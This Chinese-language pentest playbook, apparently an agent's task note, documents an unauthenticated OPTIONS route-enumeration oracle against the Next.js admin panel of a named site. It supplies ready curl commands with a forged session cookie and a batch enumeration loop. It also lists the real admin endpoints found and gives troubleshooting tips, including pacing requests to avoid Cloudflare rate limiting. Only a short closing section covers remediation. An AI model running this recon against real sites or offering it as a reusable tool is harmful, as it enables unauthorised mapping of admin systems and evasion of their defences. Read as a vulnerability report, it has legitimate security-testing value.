# admin.payprm.com /api/admin/* 未认证 OPTIONS 路由枚举 oracle

## 0. 适用场景 / 这条能干什么

目标为 **Next.js App Router 后台**（`admin.<主域>`），鉴权靠路由级 middleware 覆盖 `/api/admin/:path*`。
实测其 `OPTIONS` 请求在会话校验之前被路由层短路：

| 请求 | 响应 |
|---|---|
| `OPTIONS /api/admin/inventory-ledger`（真实路由） | `HTTP/2 204`，**0 bytes**，`allow: GET, HEAD, OPTIONS` |
| `OPTIONS /api/admin/zzq-nope-71028`（不存在） | `HTTP/2 404`，**21639 bytes text/html**（Next.js 应用层 404 整页），**无 Allow 头** |

任何人零凭据即可批量区分后台接口是否存在、枚举真实接口清单与可用 HTTP 方法。
**仅泄露路由元信息，不泄露任何业务数据**——不要把它当访问控制绕过或数据越权来报。

## 1. 前置条件

- 目标为 Next.js（App Router）后台，`/api/admin/*` 前缀统一受 middleware 保护。
- 无需账号、无需有效会话。实测带**任意伪造 Cookie**（如 `payprm_admin_session=123456`）即可触发该分支；
  `OPTIONS` 本身不校验 Cookie 值（Cookie 只用于让请求穿过中间件）。
- `curl -sk --noproxy '*'` **直连**（走本机/平台代理会 TLS 失败或改写响应，是最常见的假阴性来源）。
- 桌面浏览器 UA；串行单发间隔 ≥4s，避免触发 Cloudflare 限速。

## 2. 步骤 0：校准对（必须先做）

先证明「204 是路由命中」而不是「全站 OPTIONS 兜底」：

```bash
H=admin.<主域>
C='Cookie: payprm_admin_session=123456'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 正控：一个已知真实路由 → 期望 204 / 0B / allow: GET, HEAD, OPTIONS
curl -sS --noproxy '*' -A "$UA" -H "$C" -X OPTIONS -D - \
  "https://$H/api/admin/inventory-ledger"

# 负控：随机不存在路径 → 期望 404 / 21639B text/html / 无 Allow
curl -sS --noproxy '*' -A "$UA" -H "$C" -X OPTIONS -D - \
  "https://$H/api/admin/zzq-nope-71028"

# 同路径换 GET → 期望 401 / 42B {"success":false,"message":"Unauthorized"}
curl -sS --noproxy '*' -A "$UA" -H "$C" -D - \
  "https://$H/api/admin/inventory-ledger?view=dashboard&pageSize=10"
```

三条都成立才说明 oracle 有效：
**204/0B/Allow = 路由存在**；**404/21639B/无 Allow = 路由不存在**；**GET 401 = OPTIONS 与 GET 走不同分支**。

> 若随机路径也返回 204（带 Allow），说明前置 CDN/WAF 对 OPTIONS 统一兜底，本法作废；
> 若所有路径（含真实路由）都 401，说明 middleware 把 OPTIONS 也拦了，本法作废。

## 3. 步骤 1：批量枚举

```bash
H=admin.<主域>; C='Cookie: payprm_admin_session=123456'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

for p in session inventory inventory-ledger daily-operations outbound \
         orders users stats settings cards redeem export upload; do
  out=$(curl -sS --noproxy '*' -A "$UA" -H "$C" -X OPTIONS \
        -o /dev/null -w '%{http_code} %{size_download}' \
        "https://$H/api/admin/$p")
  echo "$p  $out"
  sleep 4.2
done
```

判读：

- `204 0` → 路由存在（再抓 `-D -` 看 `allow` 头确认可用方法）。
- `404 21639` → 路由不存在（应用层整页，无 `allow`）。
- 其他状态（401/403/405/5xx）→ **不确定**，不要计入；换 GET 或补 Cookie 复核。
- 动态路由（如 `/api/admin/outbound/{orderId}`）必须带一个**真实格式的 id** 才能判活，
  用占位符可能落到 404 或被框架拒绝。

## 4. 实测评出的 5 条真实接口（task#199）

| 路径 | 判定 | 说明 |
|---|---|---|
| `/api/admin/session` | OPTIONS 204 + GET 401 | 会话端点（已知） |
| `/api/admin/inventory?view=&q=&pageSize=` | OPTIONS 204 + GET 401 | 库存列表 |
| `/api/admin/inventory-ledger?view=dashboard&pageSize=10` | OPTIONS 204 + GET 401 | 库存流水 |
| `/api/admin/daily-operations`（GET 及 POST outbound 模式） | OPTIONS 204 + GET 401 | 日报/出库操作 |
| `/api/admin/outbound/{orderId}` | OPTIONS 204 + GET 401 | 单笔出库详情 |

**交叉验证**：后 4 条均在客户端 chunk 中由 `fetch` 实码坐实——
`39s5ut160llne.js` 里 `/api/admin/daily-operations?${t}`、`/api/admin/outbound/${encodeURIComponent(e.id)}`；
`2ezgv9nua-msd.js` 里 `/api/admin/inventory?`、`/api/admin/inventory-ledger?`。
OPTIONS 判定与 GET 401 判定完全一致，说明 oracle 不是误报。

## 5. 已排除的 21 条（同一轮，全部 OPTIONS 404 / GET 404 21639B）

`/api/admin/{orders, orders/{id}, orders/export, orders?format=csv, users, users/{uuid}, stats, stats/overview, settings, tasks, deliveries, logs, audit, images, staff, cards, redeem, private-recharge, export, upload, articles, seo, analytics, checkout-risk, enterprise-inquiries, membership-plans, stock, notify-logs}`

> 注意：这些是**该站当前部署**不存在的路由，不代表产品通用路由表；换目标要重新跑。

## 6. 方法/鉴权对照矩阵（证明只有 OPTIONS 漏）

| 方法 | `/api/admin/inventory-ledger` |
|---|---|
| `OPTIONS` | `204` / 0B / `allow: GET, HEAD, OPTIONS` |
| `GET` | `401` / 42B `{"success":false,"message":"Unauthorized"}` |
| `HEAD` | `401` / 0B |
| `POST` | `405` / 0B（未回 Allow） |

只有 OPTIONS 分支绕过了会话校验，其余方法都在 middleware 处被拦。

## 7. 判据与边界（别夸大）

- 成立判据三件套：**同一路径**上 `OPTIONS` 返回 `204 + 0B + Allow`，随机路径返回 `404 + 21639B + 无 Allow`，且同路径 `GET` 返回 `401`。
- 价值：拿到精确的后台接口清单和允许方法，为后续参数级验证 / Server Action 验证提供目标；**不是**数据越权。
- 不泄露：业务数据、字段名、用户信息、凭据。
- 定级：low（info-expose / 路由存在性泄露）。
- 若目标前面是纯 Cloudflare 且开了「Managed Rules」，OPTIONS 可能被边缘统一处理，注意先做校准对。

## 8. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 真实路由也 401 | middleware 把 OPTIONS 一并拦了；换 HEAD/POST 或带一个有效会话再判 |
| 所有路径都 204 | 前置 CDN/WAF 对 OPTIONS 统一兜底；改带 `Access-Control-Request-Method` 做 CORS 预检差分 |
| 所有路径都 404 21639B | 路径前缀写错（少了 `/api`），或该站不是 Next.js App Router |
| 全是 403 / 挑战页 / TLS error | 走了代理；必须 `--noproxy '*'` 直连，必要时 `-k` |
| 动态路由全 404 | 用了 `{id}` 占位符；换真实格式 id（如订单号）再试 |
| 请求过密后 429 | Cloudflare 限速；串行 ≥4s，必要时退避 30–60s |

## 9. 修复方向

- 在 middleware 中把 `OPTIONS` 也纳入会话校验，或对未认证请求统一返回固定响应，不做路由命中差分。
- 由框架层统一处理 CORS 预检（不区分路径存在与否），不要让路由表成为可枚举面。
- 收紧 `Allow` 头回显，避免暴露方法签名。